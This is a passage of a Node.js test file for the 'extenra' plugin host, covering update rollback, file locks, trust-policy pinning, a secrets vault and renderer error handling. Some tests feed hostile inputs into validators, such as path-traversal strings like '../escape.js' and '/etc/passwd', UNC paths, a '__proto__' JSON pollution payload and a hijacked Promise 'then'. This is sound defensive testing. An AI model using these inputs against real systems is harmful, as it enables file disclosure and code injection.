        if (sawRuntimeSwapRename && String(p) === loaderPath) {
          postSwapLoaderFailTriggered = true;
          const e = new Error('EIO_POST_SWAP_LOADER');
          e.code = 'EIO';
          throw e;
        }
        return fs.promises.open(p, flags, mode);
      },
    };

    const swapRes = await applyHostUpdate({
      currentHostVersion: '6.0.0',
      hostDataDir: tmpDir,
      runtimeBaseDir: runtimeBase,
      loaderScriptPath: loaderPath,
      trustedSourcesPolicy: trustedPol,
      fsPromises: postSwapFailFsp,
      fetchJson: async () => ({
        ok: true,
        status: 200,
        data: {
          tag_name: 'v6.0.1',
          draft: false,
          prerelease: false,
          html_url: 'https://github.com/jaeseongs95/extenra/releases/tag/v6.0.1',
          published_at: '2026-12-15T00:00:00Z',
          assets: [
            { name: 'extenra-runtime-v6.0.1.tar.gz', browser_download_url: 'https://release-assets.githubusercontent.com/extenra-runtime-v6.0.1.tar.gz', digest: `sha256:${hostSha}` },
            { name: 'SHA256SUMS.txt', browser_download_url: 'https://release-assets.githubusercontent.com/SHA256SUMS.txt' },
          ],
        },
      }),
      fetchBuffer: async (url) => {
        if (url.endsWith('SHA256SUMS.txt')) {
          return { ok: true, status: 200, buffer: Buffer.from(`${hostSha}  extenra-runtime-v6.0.1.tar.gz\n`, 'utf8') };
        }
        return { ok: true, status: 200, buffer: hostTgz };
      },
    });
    assert.equal(sawRuntimeSwapRename, true, 'Runtime swap must actually execute before post-swap loader read failure');
    assert.equal(postSwapLoaderFailTriggered, true, 'Post-swap loader read failure branch must actually execute');
    assert.equal(swapRes.ok, false);
    assert.equal(swapRes.reason, 'ERR_LOADER_SCRIPT_UNREADABLE');
    assert.equal(fs.readFileSync(path.join(existingTargetDir, 'marker.txt'), 'utf8'), 'OLD_CORRUPT_RUNTIME', 'Post-swap loader failure must roll back to previous runtime');
    const bakDirs = fs.readdirSync(runtimeBase).filter((n) => n.includes('.bak.'));
    assert.deepEqual(bakDirs, [], 'Rollback must leave zero .bak.* orphan directories');

    // 4. Child Node process proves writeAtomicUtf8FileSafeAsync retry keeps event loop alive (no .unref() silent exit)
    const retryTarget = path.join(tmpDir, 'retry-alive.json');
    const childScript = `
      const fs = require('node:fs');
      const { writeAtomicUtf8FileSafeAsync } = require(${JSON.stringify(path.resolve(__dirname, '..', '..', 'src', 'adapters', 'fs-safety.js'))});
      const origRename = fs.promises.rename;
      let calls = 0;
      fs.promises.rename = async (a, b) => {
        calls += 1;
        if (calls <= 2) { const e = new Error('TRANSIENT_EPERM'); e.code = 'EPERM'; throw e; }
        return origRename.call(fs.promises, a, b);
      };
      writeAtomicUtf8FileSafeAsync(${JSON.stringify(retryTarget)}, '{"ok":true}\\n', { maxBytes: 4096, errPrefix: 'ERR_TEST' }).then((r) => {
        console.log('CHILD_DONE:' + JSON.stringify(r));
      });
    `;
    const childDir = fs.mkdtempSync(path.join(os.tmpdir(), 'extenra-retry-probe-'));
    const childFile = path.join(childDir, 'retry.cjs');
    let child;
    try {
      fs.writeFileSync(childFile, childScript, 'utf8');
      child = spawnSync(process.execPath, [childFile], { encoding: 'utf8', timeout: 10000 });
    } finally {
      fs.rmSync(childDir, { recursive: true, force: true });
    }
    assert.equal(child.status, 0, `Child process failed: ${child.stderr}`);
    assert.match(child.stdout, /CHILD_DONE:\{"ok":true/);
    assert.equal(fs.readFileSync(retryTarget, 'utf8'), '{"ok":true}\n');
    assert.deepEqual(fs.readdirSync(tmpDir).filter((n) => n.includes('.tmp.')), []);

    // 5. Sync/Async error-code & descriptor parity
    const syncBad = writeAtomicUtf8FileSafe('\\\\bad\\share\\x.json', '{}', { maxBytes: 1024, errPrefix: 'ERR_PARITY' });
    const asyncBad = await writeAtomicUtf8FileSafeAsync('\\\\bad\\share\\x.json', '{}', { maxBytes: 1024, errPrefix: 'ERR_PARITY' });
    assert.equal(syncBad.reason, asyncBad.reason);
    const syncDesc = resolveRemoteBundleDescriptor(path.join(tmpDir, 'missing-remote-dist'));
    const asyncDesc = await resolveRemoteBundleDescriptorAsync(path.join(tmpDir, 'missing-remote-dist'));
    assert.equal(syncDesc.ok, asyncDesc.ok);
    assert.equal(syncDesc.reason, asyncDesc.reason);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-51: full Main/Adapters async zero-sync-syscall audit and structured safe-json/net-fetch error codes', async () => {
  const http = require('node:http');
  const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
  const { createSettingsBridge } = require('../../src/runtime/main/settings-bridge');
  const { createRemoteBridgeServer } = require('../../src/runtime/main/remote-bridge-server');
  const { createMainHookRunner } = require('../../src/runtime/main/main-hook-runner');
  const { createNetFetchBroker } = require('../../src/runtime/main/net-fetch-broker');
  const { createSecretsVault } = require('../../src/runtime/main/secrets-vault');
  const { parseSafeJson, isUnsafeProtoKeyError } = require('../../src/runtime/shared/safe-json');

  // 1. Structured safe-json proto-key error code
  let protoErr = null;
  try {
    parseSafeJson('{"__proto__":{"polluted":1}}');
  } catch (err) {
    protoErr = err;
  }
  assert.ok(protoErr);
  assert.equal(protoErr.code, 'ERR_UNSAFE_JSON_PROTO_KEY');
  assert.equal(isUnsafeProtoKeyError(protoErr), true);

  const tmpDir = makeTempDir('extenra-v600-51-');
  try {
    const cfgFile = path.join(tmpDir, 'app-config.json');
    const backupDir = path.join(tmpDir, 'backups');
    const settingsDir = path.join(tmpDir, 'settings');
    const addonsDir = path.join(tmpDir, 'addons.d');
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const policyPath = path.join(tmpDir, 'trust-policy.json');
    fs.mkdirSync(backupDir, { recursive: true });
    fs.mkdirSync(settingsDir, { recursive: true });
    fs.mkdirSync(addonsDir, { recursive: true });
    fs.mkdirSync(pluginsRoot, { recursive: true });
    fs.writeFileSync(cfgFile, '{"a":1}\n', 'utf8');
    fs.writeFileSync(path.join(settingsDir, 'demo.json'), '{"s":1}\n', 'utf8');

    const plugId = 'com.ex.zerosync';
    const plugDir = path.join(pluginsRoot, plugId);
    fs.mkdirSync(path.join(plugDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'hook.cjs'), 'exports.onMainReady = () => {}; exports.dispose = () => {};\n', 'utf8');
    const manifest = createV4Manifest({
      pluginId: plugId,
      trustLevel: 'trusted',
      capabilities: ['renderer', 'mainHook'],
      entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' }, mainHookScript: 'hook.cjs' },
      settingsBridge: { fileName: 'demo.json', maxBytes: 4096 },
      configBridge: { scopes: [{ scopeId: 's:rw', access: 'rw', maxBytes: 4096 }] },
      permissions: { secrets: { maxKeys: 8, maxBytes: 1024, allowRead: true } },
    });
    fs.writeFileSync(path.join(addonsDir, `${plugId}.json`), JSON.stringify(manifest, null, 2), 'utf8');
    const rSha = snapshotRendererBundleInMemory(plugDir, manifest.entry.rendererBundle).bundleSha256;
    const { snapshotPluginBundleInMemory } = require('../../src/runtime/main/trust-verifier');
    const mSha = snapshotPluginBundleInMemory(plugDir).bundleSha256;
    fs.writeFileSync(
      policyPath,
      JSON.stringify({ schemaVersion: 2, approved: { [plugId]: { pluginId: plugId, version: '1.0.0', rendererMode: 'bundle', rendererBundleSha256: rSha, mainHookBundleSha256: mSha } } }),
      'utf8'
    );

    // 2. configBridge readScopeForPluginAsync / writeScopeForPluginAsync / listBackupsForPluginAsync: 0 sync FS hits
    const cb = createConfigBridge({
      configScopes: { 's:rw': { kind: 'file', path: cfgFile, access: 'rw', maxBytes: 4096, backupDir } },
    });
    const cbBinding = { pluginId: plugId, scopes: [{ scopeId: 's:rw', access: 'rw', maxBytes: 4096 }] };
    const rRes = await runWithZeroSyncSpy('configBridge.readScopeForPluginAsync', () => cb.readScopeForPluginAsync(plugId, cbBinding, 's:rw'));
    assert.equal(rRes.ok, true);
    const wRes = await runWithZeroSyncSpy('configBridge.writeScopeForPluginAsync', () => cb.writeScopeForPluginAsync(plugId, cbBinding, 's:rw', '{"a":2}\n'));
    assert.equal(wRes.ok, true);
    const bRes = await runWithZeroSyncSpy('configBridge.listBackupsForPluginAsync', () => cb.listBackupsForPluginAsync(plugId, cbBinding, 's:rw'));
    assert.equal(bRes.ok, true);

    // 3. settingsBridge.readSnapshotForPluginAsync: 0 sync FS hits
    const sb = createSettingsBridge({ settingsDataDir: settingsDir });
    const sRes = await runWithZeroSyncSpy('settingsBridge.readSnapshotForPluginAsync', () =>
      sb.readSnapshotForPluginAsync(plugId, { pluginId: plugId, fileName: 'demo.json', maxBytes: 4096 })
    );
    assert.equal(sRes.status, 'ok');
    sb.dispose();

    // 4. hostAdminService.getStateAsync: 0 sync FS hits
    const admin = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath: policyPath,
      profile: { id: 'test-host', supportedCapabilities: ['renderer', 'mainHook'] },
    });
    const stRes = await runWithZeroSyncSpy('hostAdminService.getStateAsync', () => admin.getStateAsync());
    assert.equal(stRes.ok, true);

    // 5. remoteBridgeServer /v1/settings/read & /v1/config/read: 0 sync FS hits
    const rbs = createRemoteBridgeServer({
      configPath: path.join(tmpDir, 'rbs.json'),
      addonsDir,
      trustPolicyPath: policyPath,
      strictTrustPolicy: true,
      planCurrentAddonsAsync: async () => ({
        active: [{ pluginId: plugId, source: path.join(addonsDir, `${plugId}.json`), manifest, resolvedEntries: { pluginRootDir: plugDir, rendererBundleRoot: path.join(plugDir, 'src'), mainHookScript: path.join(plugDir, 'hook.cjs') } }],
        disabled: [],
        rejected: [],
      }),
      readCurrentPolicyAsync: async () => JSON.parse(await fs.promises.readFile(policyPath, 'utf8')),
      settingsBridge: createSettingsBridge({ settingsDataDir: settingsDir }),
      configBridge: cb,
    });
    const started = await rbs.configure({ enabled: true, port: 0, bindHost: '127.0.0.1' });
    assert.equal(started.ok, true);
    try {
      await runWithZeroSyncSpy('remoteBridgeServer /v1/config/read', async () => {
        const res = await fetch(`http://127.0.0.1:${started.status.listeningPort}/v1/config/read`, {
          method: 'POST',
          headers: { Authorization: `Bearer ${started.status.token}`, 'Content-Type': 'application/json' },
          body: JSON.stringify({ pluginId: plugId, scopeId: 's:rw' }),
        });
        assert.equal(res.status, 200);
        const json = await res.json();
        assert.equal(json.ok, true);
      });
    } finally {
      await rbs.dispose();
    }

    // 6. netFetchBroker async secret lookup: 0 sync FS hits
    const vault = createSecretsVault({
      vaultPath: path.join(tmpDir, 'vault.json'),
      safeStorage: {
        isEncryptionAvailable: () => true,
        encryptString: (s) => Buffer.from(String(s), 'utf8'),
        decryptString: (b) => Buffer.from(b).toString('utf8'),
      },
    });
    const secBinding = { pluginId: plugId, maxKeys: 8, maxBytes: 1024, allowRead: false };
    assert.equal((await vault.setSecretAsync(plugId, secBinding, 'apiKey', 'secret-val')).ok, true);
    let gotHdr = null;
    const srv = http.createServer((req, res) => {
      gotHdr = req.headers['x-tok'] || null;
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('ok');
    });
    await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
    const port = srv.address().port;
    try {
      const broker = createNetFetchBroker({
        resolveDynamicLoopbackPorts: () => [port],
        resolvePluginSecret: (pid, key, b) => vault.resolveSecretForHostAsync(pid, b.secretsBinding, key),
      });
      const netRes = await runWithZeroSyncSpy('netFetchBroker.fetchForPlugin(async secret)', () =>
        broker.fetchForPlugin(
          { pluginId: plugId, allowLoopback: true, localLoopback: ['api'], httpsHosts: [], secretsBinding: secBinding },
          `http://127.0.0.1:${port}/ping`,
          { secretHeaders: { 'X-Tok': { secretKey: 'apiKey', prefix: 'Bearer ' } }, timeoutMs: 2000 }
        )
      );
      assert.equal(netRes.ok, true);
      assert.equal(gotHdr, 'Bearer secret-val');
    } finally {
      await new Promise((resolve) => srv.close(resolve));
    }

    // 7. mainHookRunner.reconcile activates with async bundle verification (module require itself is synchronous Node CJS)
    const mhRunner = createMainHookRunner({ pluginsRootDir: pluginsRoot, strictTrustPolicy: true });
    await mhRunner.reconcile(
      [{ pluginId: plugId, manifest, resolvedEntries: { pluginRootDir: plugDir, mainHookScript: path.join(plugDir, 'hook.cjs') } }],
      JSON.parse(fs.readFileSync(policyPath, 'utf8'))
    );
    await mhRunner.disposeAll();
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-52: async lock contention/reclaim, async mainHook/manifest/stat-vector/config/settings/secrets/fsPort error boundaries, and renderer diagnostic callback isolation', async () => {
  const {
    acquireExclusiveLockDetailedAsync,
    releaseExclusiveLockAsync,
  } = require('../../src/adapters/fs-lock-atomic');
  const { loadVerifiedMainHookModuleAsync, snapshotPluginBundleInMemory } = require('../../src/runtime/main/trust-verifier');
  const {
    validateMainHookScriptRelPath,
    computeBundleStatVectorAsync,
  } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { validateAddonManifestAsync } = require('../../src/core/manifest-validator');
  const { createConfigBridge } = require('../../src/runtime/main/config-bridge');
  const { createSettingsBridge } = require('../../src/runtime/main/settings-bridge');
  const { createSecretsVault } = require('../../src/runtime/main/secrets-vault');
  const { createServiceBus } = require('../../src/runtime/renderer/service-bus');
  const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
  const { createSectionActionRegistry } = require('../../src/runtime/renderer/section-action-registry');
  const { shadowThenableOnResolvedValue, invokePromiseSafe } = require('../../src/runtime/renderer/promise-safe');

  const tmpDir = makeTempDir('extenra-v600-52-');
  try {
    // 1. fs-lock-atomic async: acquire, contention timeout, stale lock reclaim, non-dir busy, wrong-token release, unsafe path
    const lockPath = path.join(tmpDir, 'test.lock');
    assert.equal((await acquireExclusiveLockDetailedAsync('')).ok, false);
    assert.equal((await acquireExclusiveLockDetailedAsync('\\\\unc\\share\\bad.lock')).ok, false);
    const held = await acquireExclusiveLockDetailedAsync(lockPath, 60000, { retryDelaysMs: [10, 10] });
    assert.equal(held.ok, true);
    const contended = await acquireExclusiveLockDetailedAsync(lockPath, 60000, { retryDelaysMs: [10, 10] });
    assert.equal(contended.ok, false);
    assert.ok(typeof contended.code === 'string' && contended.code.length > 0);
    // Wrong token must not destroy held lock
    await releaseExclusiveLockAsync(lockPath, 'wrong-token');
    assert.equal(fs.existsSync(lockPath), true);
    await releaseExclusiveLockAsync(lockPath, held.token, held.identity);
    assert.equal(fs.existsSync(lockPath), false);

    // Stale lock reclaim
    const staleLockPath = path.join(tmpDir, 'stale.lock');
    fs.mkdirSync(staleLockPath, { recursive: true });
    fs.writeFileSync(path.join(staleLockPath, 'owner.json'), JSON.stringify({ token: 'old', pid: 999999 }), 'utf8');
    const past = new Date(Date.now() - 120000);
    fs.utimesSync(path.join(staleLockPath, 'owner.json'), past, past);
    fs.utimesSync(staleLockPath, past, past);
    const reclaimed = await acquireExclusiveLockDetailedAsync(staleLockPath, 2000, { retryDelaysMs: [10, 20] });
    assert.equal(reclaimed.ok, true);
    await releaseExclusiveLockAsync(staleLockPath, reclaimed.token, reclaimed.identity);

    // Non-directory lock collision fails closed
    const fileLockPath = path.join(tmpDir, 'file.lock');
    fs.writeFileSync(fileLockPath, 'not-a-dir', 'utf8');
    const nonDirRes = await acquireExclusiveLockDetailedAsync(fileLockPath, 2000, { retryDelaysMs: [10, 10] });
    assert.equal(nonDirRes.ok, false);

    // 2. validateMainHookScriptRelPath & computeBundleStatVectorAsync boundaries
    const plugRoot = path.join(tmpDir, 'plugins', 'com.ex.b52');
    const srcDir = path.join(plugRoot, 'src');
    const subDir = path.join(srcDir, 'sub');
    fs.mkdirSync(subDir, { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(subDir, 'util.js'), 'module.exports = { a: 1 };\n', 'utf8');
    fs.writeFileSync(path.join(plugRoot, 'hook.cjs'), 'exports.onMainReady = () => {};\n', 'utf8');
    assert.equal(validateMainHookScriptRelPath(plugRoot, ''), null);
    for (const badRel of ['   ', ' hooks/main.js ', 123, '../escape.js', 'C:\\abs.js', '/etc/passwd', 'sub/trailing.', 'sub/CON.js']) {
      assert.throws(() => validateMainHookScriptRelPath(plugRoot, badRel), /ERR_BUNDLE_UNSAFE_PATH/);
    }
    const spec = { format: 'cjs', rootDir: 'src', entryFile: 'index.js' };
    const vecOk = await computeBundleStatVectorAsync(plugRoot, spec);
    assert.ok(vecOk && typeof vecOk.cacheKey === 'string');
    assert.equal(await computeBundleStatVectorAsync(path.join(tmpDir, 'no-such'), spec), null);
    // Hardlink inside bundle invalidates computeBundleStatVectorAsync
    const extTarget = path.join(tmpDir, 'outside.js');
    const hlInside = path.join(srcDir, 'hl.js');
    fs.writeFileSync(extTarget, 'module.exports = 1;\n', 'utf8');
    fs.linkSync(extTarget, hlInside);
    assert.equal(await computeBundleStatVectorAsync(plugRoot, spec), null);
    fs.unlinkSync(hlInside);
    // Junction inside bundle invalidates computeBundleStatVectorAsync
    const juncInside = path.join(srcDir, 'junc-sub');
    fs.symlinkSync(tmpDir, juncInside, 'junction');
    assert.equal(await computeBundleStatVectorAsync(plugRoot, spec), null);
    fs.unlinkSync(juncInside);

    // 3. loadVerifiedMainHookModuleAsync error boundaries
    const mhManifest = createV4Manifest({
      pluginId: 'com.ex.b52',
      trustLevel: 'trusted',
      capabilities: ['renderer', 'mainHook'],
      entry: { rendererBundle: spec, mainHookScript: 'hook.cjs' },
    });
    const mhSha = snapshotPluginBundleInMemory(plugRoot).bundleSha256;
    const mhNotApproved = await loadVerifiedMainHookModuleAsync(path.join(plugRoot, 'hook.cjs'), plugRoot, mhManifest, { approved: {} }, { strictTrustPolicy: true });
    assert.equal(mhNotApproved.ok, false);
    assert.equal(mhNotApproved.reason, 'ERR_TRUST_POLICY_NOT_APPROVED');
    const mhMissingPin = await loadVerifiedMainHookModuleAsync(
      path.join(plugRoot, 'hook.cjs'),
      plugRoot,
      mhManifest,
      { approved: { 'com.ex.b52': { pluginId: 'com.ex.b52' } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhMissingPin.ok, false);
    assert.equal(mhMissingPin.reason, 'ERR_TRUST_POLICY_MISSING_MAIN_HOOK_PIN');
    const mhUnsafe = await loadVerifiedMainHookModuleAsync(
      '\\\\unc\\share\\hook.cjs',
      plugRoot,
      mhManifest,
      { approved: { 'com.ex.b52': { mainHookBundleSha256: mhSha } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhUnsafe.ok, false);
    assert.equal(mhUnsafe.reason, 'ERR_MAIN_HOOK_UNSAFE_PATH');
    const mhMissing = await loadVerifiedMainHookModuleAsync(
      path.join(plugRoot, 'missing.cjs'),
      plugRoot,
      mhManifest,
      { approved: { 'com.ex.b52': { mainHookBundleSha256: mhSha } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhMissing.ok, false);
    assert.equal(mhMissing.reason, 'ERR_MAIN_HOOK_ENTRY_MISSING');
    const mhEscape = await loadVerifiedMainHookModuleAsync(
      extTarget,
      plugRoot,
      mhManifest,
      { approved: { 'com.ex.b52': { mainHookBundleSha256: mhSha } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhEscape.ok, false);
    assert.equal(mhEscape.reason, 'ERR_MAIN_HOOK_ESCAPES_PLUGIN_ROOT');
    const mhIntegrityMismatch = await loadVerifiedMainHookModuleAsync(
      path.join(plugRoot, 'hook.cjs'),
      plugRoot,
      { ...mhManifest, integrity: { mainHookBundleSha256: '0'.repeat(64) } },
      { approved: { 'com.ex.b52': { mainHookBundleSha256: mhSha } } },
      { strictTrustPolicy: true }
    );
    assert.equal(mhIntegrityMismatch.ok, false);
    assert.equal(mhIntegrityMismatch.reason, 'ERR_MANIFEST_BUNDLE_INTEGRITY_MISMATCH');

    // 4. validateAddonManifestAsync & node-fs-port async boundaries
    const fsPort = createNodeFileSystemPort();
    assert.equal(await fsPort.existsAsync(path.join(tmpDir, 'nope')), false);
    assert.equal(await fsPort.isFileAsync(path.join(tmpDir, 'nope')), false);
    assert.equal(await fsPort.isDirectoryAsync(path.join(tmpDir, 'nope')), false);
    assert.equal(await fsPort.isSymbolicLinkAsync(path.join(tmpDir, 'nope')), false);
    const valOk = await validateAddonManifestAsync(mhManifest, {
      pluginsRootDir: path.join(tmpDir, 'plugins'),
      checkFilesExist: true,
      fsPort,
    });
    assert.equal(valOk.ok, true);
    const valMissingEntry = await validateAddonManifestAsync(
      { ...mhManifest, entry: { rendererBundle: { format: 'cjs', rootDir: 'missing-dir', entryFile: 'index.js' } } },
      { pluginsRootDir: path.join(tmpDir, 'plugins'), checkFilesExist: true, fsPort }
    );
    assert.equal(valMissingEntry.ok, false);

    // 5. config-bridge readScopeForPluginAsync, settings-bridge readSnapshotForPluginAsync, secrets-vault *Async boundaries
    const cfgFile = path.join(tmpDir, 'cfg52.json');
    fs.writeFileSync(cfgFile, '{"x":1}\n', 'utf8');
    const cb = createConfigBridge({ configScopes: { 's:rw': { kind: 'file', path: cfgFile, access: 'rw', maxBytes: 4096 } } });
    const cbBinding = { pluginId: 'com.ex.b52', scopes: [{ scopeId: 's:rw', access: 'rw' }, { scopeId: 's:unsupported', access: 'rw' }] };
    assert.equal((await cb.readScopeForPluginAsync('com.ex.b52', cbBinding, '')).reason, 'ERR_INVALID_CONFIG_SCOPE_ID');
    assert.equal((await cb.readScopeForPluginAsync('com.ex.b52', cbBinding, 's:undeclared')).reason, 'ERR_CONFIG_SCOPE_NOT_DECLARED');
    assert.equal((await cb.readScopeForPluginAsync('com.ex.b52', cbBinding, 's:unsupported')).reason, 'ERR_CONFIG_SCOPE_NOT_SUPPORTED');

    const sb = createSettingsBridge({ settingsDataDir: tmpDir });
    const snap1 = await sb.readSnapshotForPluginAsync('com.ex.b52', { fileName: 'cfg52.json', maxBytes: 4096 });
    assert.equal(snap1.status, 'ok');
    const snap2 = await sb.readSnapshotForPluginAsync('com.ex.b52', { fileName: 'cfg52.json', maxBytes: 4096 });
    assert.equal(snap2.status, 'ok');
    sb.dispose();
    assert.equal((await sb.readSnapshotForPluginAsync('com.ex.b52', { fileName: 'cfg52.json' })).reason, 'ERR_SETTINGS_BRIDGE_DISPOSED');

    const vault = createSecretsVault({
      vaultPath: path.join(tmpDir, 'v52.json'),
      safeStorage: { isEncryptionAvailable: () => true, encryptString: (s) => Buffer.from(String(s)), decryptString: (b) => b.toString('utf8') },
    });
    const noReadBinding = { pluginId: 'com.ex.b52', maxKeys: 4, maxBytes: 256, allowRead: false };
    const readBinding = { pluginId: 'com.ex.b52', maxKeys: 4, maxBytes: 256, allowRead: true };
    assert.equal((await vault.getSecretAsync('com.ex.b52', noReadBinding, 'k1')).reason, 'ERR_SECRETS_READ_NOT_ALLOWED');
    assert.equal((await vault.getSecretAsync('com.ex.b52', readBinding, 'missing')).exists, false);
    assert.equal((await vault.resolveSecretForHostAsync('com.ex.b52', noReadBinding, 'missing')).reason, 'ERR_SECRET_NOT_FOUND:missing');
    assert.equal((await vault.hasSecretAsync('com.ex.b52', readBinding, 'missing')).exists, false);
    assert.equal((await vault.deleteSecretAsync('com.ex.b52', readBinding, 'missing')).deleted, false);

    // 6. Direct-loaded promise-safe frozen Proxy guard & onFailed throw containment
    Object.defineProperty(Object.prototype, 'then', {
      configurable: true,
      get() {
        return function hijacked(res) { res('HIJACKED'); };
      },
    });
    try {
      const frozen = Object.freeze({ ok: 123 });
      const guarded = shadowThenableOnResolvedValue(frozen);
      assert.equal(guarded.then, undefined);
      assert.equal(guarded.ok, 123);
    } finally {
      delete Object.prototype.then;
    }
    await assert.rejects(
      () => invokePromiseSafe(() => { throw new Error('E1'); }, null, () => { throw new Error('E2'); }),
      /E2/
    );

    // 7. Renderer error-reporting callbacks (service-bus, kernel.listHostActions, status-item-registry, section-action-registry)
    const busErrs = [];
    const bus = createServiceBus({
      onServiceRegistryChange: () => { throw new Error('REG_CHANGE_BOOM'); },
      onBusError: (label, err) => busErrs.push(`${label}:${err.message}`),
    });
    const meta = {
      pluginId: 'com.ex.b52',
      trustLevel: 'trusted',
      permissions: { services: { provide: [{ name: 'com.ex.b52.demo', allowedCallers: ['com.ex.b52'] }], consume: ['com.ex.b52.demo'] } },
    };
    bus.onDidChange('com.ex.b52', 'com.ex.b52.demo', () => { throw new Error('LISTENER_BOOM'); });
    bus.provide(meta, 'com.ex.b52.demo', { ping: () => 'pong' });
    assert.ok(busErrs.some((e) => e.includes('REG_CHANGE_BOOM')));
    assert.ok(busErrs.some((e) => e.includes('LISTENER_BOOM')));

    const { kernel, token, errors: kernelErrs } = createKernelForTest();
    const actHandle = kernel.createPluginHandle(createV4Manifest({ pluginId: 'com.ex.act52' }), token);
    actHandle.ui.registerCommand('cmd1', {
      label: 'Fallback Label',
      getLabel: () => { throw new Error('GET_LABEL_BOOM'); },
      run: () => {},
    });
    const actions = kernel.listHostActions(token);
    assert.equal(actions.length, 1);
    assert.equal(actions[0].label, 'Fallback Label');
    const allKernelErrs = [...kernelErrs, ...(kernel.getErrors(token) || [])];
    assert.ok(allKernelErrs.some((e) => e.pluginId === 'com.ex.act52' && String(e.detail || '').includes('GET_LABEL_BOOM')));
    kernel.disposePlugin('com.ex.act52', token);

    const statusErrs = [];
    const sReg = createStatusItemRegistry(null, {}, {
      surface: 'remote-web',
      themeAndI18n: { onLocaleDidChange: () => { throw new Error('LOCALE_SUB_BOOM'); } },
      onError: (lbl, err) => statusErrs.push(`${lbl}:${err.message}`),
    });
    sReg.registerStatusItem('com.ex.s52', { id: 'it52', label: 'L', getLabel: () => 'L2' });
    sReg.dispose();
    assert.ok(statusErrs.some((m) => m.includes('LOCALE_SUB_BOOM')), 'status-item-registry must report locale subscription errors');
    const actErrs = [];
    const aReg = createSectionActionRegistry(null, {}, {
      uiSectionTargets: { header: { containerSelectors: ['.hdr'] } },
      onError: (lbl, err) => actErrs.push(`${lbl}:${err.message}`),
    });
    aReg.registerSectionAction('com.ex.a52', {
      id: 'act52',
      target: 'header',
      label: 'A',
      getLabel: () => { throw new Error('ACT_LOCALE_BOOM'); },
      onClick: () => {},
    });
    aReg.dispose();
    assert.ok(actErrs.some((m) => m.includes('ACT_LOCALE_BOOM')), 'section-action-registry must report getLabel errors');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('TC-V600-53: async manifest-validator/update-reconciler/fs-lock/trust-verifier/stat-vector fault branches and renderer onError sink isolation', async () => {
  const { acquireExclusiveLockDetailedAsync, releaseExclusiveLockAsync } = require('../../src/adapters/fs-lock-atomic');
  const { loadVerifiedMainHookModuleAsync, snapshotPluginBundleInMemory } = require('../../src/runtime/main/trust-verifier');
  const { computeBundleStatVectorAsync } = require('../../src/runtime/shared/renderer-bundle-snapshot');
  const { validateAddonManifestAsync } = require('../../src/core/manifest-validator');
  const { runDetachedHandoffReconcile } = require('../../src/adapters/electron/update-reconciler');
  const electronAsar = require('@electron/asar');
  const { createStatusItemRegistry } = require('../../src/runtime/renderer/status-item-registry');
  const { createSectionActionRegistry } = require('../../src/runtime/renderer/section-action-registry');
  const { createAddonContextV3 } = require('../../src/runtime/renderer/context-v3');

  const tmpDir = makeTempDir('extenra-v600-53-');
  try {
    // 1. validateAddonManifestAsync: missing mainHookScript, symlink ancestor, realpath escape/error, sync-only fsPort fallback
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const plugDir = path.join(pluginsRoot, 'com.ex.m53');
    const srcDir = path.join(plugDir, 'src');
    fs.mkdirSync(srcDir, { recursive: true });
    fs.writeFileSync(path.join(srcDir, 'index.js'), 'module.exports = () => {};\n', 'utf8');
    fs.writeFileSync(path.join(plugDir, 'hook.cjs'), 'exports.onMainReady = () => {};\n', 'utf8');
    const baseManifest = createV4Manifest({
      pluginId: 'com.ex.m53',
      trustLevel: 'trusted',
      capabilities: ['renderer', 'mainHook'],
      entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' }, mainHookScript: 'hook.cjs' },
    });
    const basePort = createNodeFileSystemPort();
    // Missing mainHookScript
    const missingMh = await validateAddonManifestAsync(
      { ...baseManifest, entry: { ...baseManifest.entry, mainHookScript: 'nope.cjs' } },
      { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: basePort }
    );
    assert.equal(missingMh.ok, false);
    // Sync-only fsPort fallback (no existsAsync)
    const syncOnlyPort = { ...basePort, existsAsync: undefined };
    const fallbackRes = await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: syncOnlyPort });
    assert.equal(fallbackRes.ok, true);
    // Check files disabled fallback
    const noCheckRes = await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: false, fsPort: basePort });
    assert.equal(noCheckRes.ok, true);
    // Ancestor symlink reported by async fsPort
    const symPort = { ...basePort, isSymbolicLinkAsync: async () => true };
    const symRes = await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: symPort });
    assert.equal(symRes.ok, false);
    // realpath escape for plugin root & target script + realpath throw
    const escapeRootPort = {
      ...basePort,
      realpathAsync: async (p) => (String(p).includes('com.ex.m53') ? path.join(tmpDir, 'outside') : basePort.realpathAsync(p)),
    };
    assert.equal((await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: escapeRootPort })).ok, false);
    const escapeTargetPort = {
      ...basePort,
      realpathAsync: async (p) => (String(p).endsWith('hook.cjs') ? path.join(tmpDir, 'outside.cjs') : basePort.realpathAsync(p)),
    };
    assert.equal((await validateAddonManifestAsync(baseManifest, { pluginsRootDir: pluginsRoot, checkFilesExist: true, fsPort: escapeTargetPort })).ok, false);
    const throwRpPort = {
      ...basePort,
